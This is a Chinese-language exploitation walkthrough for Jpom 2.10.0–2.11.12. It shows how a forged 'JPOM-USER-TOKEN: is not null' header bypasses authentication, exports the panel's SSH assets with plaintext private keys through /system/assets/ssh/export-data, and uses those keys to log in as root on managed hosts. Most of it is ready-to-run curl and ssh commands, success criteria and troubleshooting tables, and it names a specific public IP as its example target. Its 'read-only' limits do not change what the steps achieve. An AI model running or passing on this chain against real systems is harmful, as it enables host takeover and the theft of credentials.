# Jpom /system/assets/ssh/export-data 明文私钥导出 → SSH 直登 root

## 0. 结论

在已用 `JPOM-USER-TOKEN: is not null` 取得超管上下文的 Jpom 2.11.12 上，
`GET /system/assets/ssh/export-data` 把面板托管的 SSH 资产连同**明文私钥**以 CSV 导出
（导出内容里 cipher 为 `none`，即未加密）。用导出的 ed25519 私钥 `ssh -i` 直登该资产对应的
`root@<host>:65309`，命令回显 `uid=0(root)`。

本条把 `jpom-2.11.12-jpom-user-token-hutool-condition-auth-bypass` 第 5 节
（「WS 注入不通，需另找真实 token 或走 SSH 资产那条链路」）的最后一环补齐：
不是从超管身份"推测"主机控制，而是真的拿到了 root 会话。

## 1. 前置条件

- Jpom 版本 2.10.0 – 2.11.12，管理端口公网可达（本例 `http://156.245.207.200:3809`）。
- 已取得超管上下文：请求头 `JPOM-USER-TOKEN: is not null`（必须先做无头基线对照）。
- 面板里存在 SSH 资产且 `status=1` / `statusMsg=执行成功`（表示 Jpom 用该凭据成功连通过）。
- 目标 SSH 端口开放（本例 65309，非 22）。
- 零 Cookie；串行 ≥1s；全程只读。

## 2. 复现步骤

### 2.1 阴性基线（必做）

```bash
H='http://<host>:3809'
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "$H/system/assets/ssh/export-data"
# 期望 200 / 55B  {"code":800,"msg":"登录信息已失效,重新登录"}
```

### 2.2 带条件注入头导出 CSV

```bash
K='JPOM-USER-TOKEN: is not null'
curl -sS -H "$K" -o ssh_export_raw.csv -w '%{http_code} %{size_download}\n' \
  "$H/system/assets/ssh/export-data"
# 本例：200 / 546B
head -1 ssh_export_raw.csv
# 表头含 name / host / port / user / privateKey 一类列；私钥为多行 PEM（ed25519）
grep -o 'cipher=[^,]*' ssh_export_raw.csv | head
# 判据：cipher=none ⇒ 未加密导出
```

判据（缺一不可）：
1. 无头 55B `code:800`；
2. 带头 200 且 body 是 CSV；
3. CSV 内含 `-----BEGIN OPENSSH PRIVATE KEY-----` 形态的 PEM。

### 2.3 私钥落地并用 publickey 直登

```bash
# 从 CSV 解析 privateKey 写入 id_ed25519_jpom（保留原始换行）
chmod 600 id_ed25519_jpom
sha256sum id_ed25519_jpom        # 记一次指纹，便于复盘/比对轮换

ssh -i ./id_ed25519_jpom \
    -o BatchMode=yes -o PreferredAuthentications=publickey \
    -o StrictHostKeyChecking=no -o ConnectTimeout=10 \
    -p 65309 root@<host> "id; whoami; hostname; uname -a"
# 本例回显：uid=0(root) / root / <hostname> / Linux ... 
```

## 3. 判据表

| 观测 | 结论 |
|---|---|
| 无头 200/55B `code:800` | 鉴权正常，未绕过（基线成立） |
| 带头 200 + CSV + PEM | 私钥资产可被超管导出 |
| `ssh BatchMode=yes` 回 `uid=0` | 私钥可直接登录，主机接管成立 |
| `ssh` 回 `Permission denied (publickey)` | 私钥与资产不匹配 / 已轮换 / PEM 被截断 → 结论降级 |
| CSV 200 但 0 字节或无私钥列 | 该 workspace 无 SSH 资产，或导出被裁剪 |

## 4. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 加头仍 55B `code:800` | 头值形态错：必须是「字段名 + is not null」三元组；`${...}`、URL 编码、`token is not null` 均失效 |
| 502 / 0 字节 | 前置 nginx 拦了带引号或特殊字符的头，去掉引号 |
| 200 但 CSV 无私钥列 | 版本差异或该 workspace 无资产；换 workspaceId 再试 |
| ssh 一直挂着不返回 | 缺 `BatchMode=yes`，落进交互认证 |
| ssh `Permission denied` | 私钥换行被 CSV 解析破坏（PEM 必须保留 `\n`）；或面板从未用该私钥连通过 |
| `Connection refused` | 资产端口只对内网/面板本机开放，需从面板所在主机侧使用 |

## 5. 红线

- 只执行 `id` / `whoami` / `hostname` / `uname -a` 这类只读命令。
- 不改配置、不写文件、不新建账号、不横向到其他主机。
- 私钥正文不入库、不进报告、不复用到其他目标；只记录指纹与文件名。
- 同一会话下不要用 POST 去碰 `save*` / `update*` / `delete*` / `build` / `restart`（Jpom 空 body 也会落写）。

## 6. 检索词

Jpom、2.11.12、CVE-2026-120201、JPOM-USER-TOKEN、export-data、SSH 私钥导出、明文私钥、cipher=none、
ed25519、publickey 直登、BatchMode、65309、root、主机接管、运维面板、privesc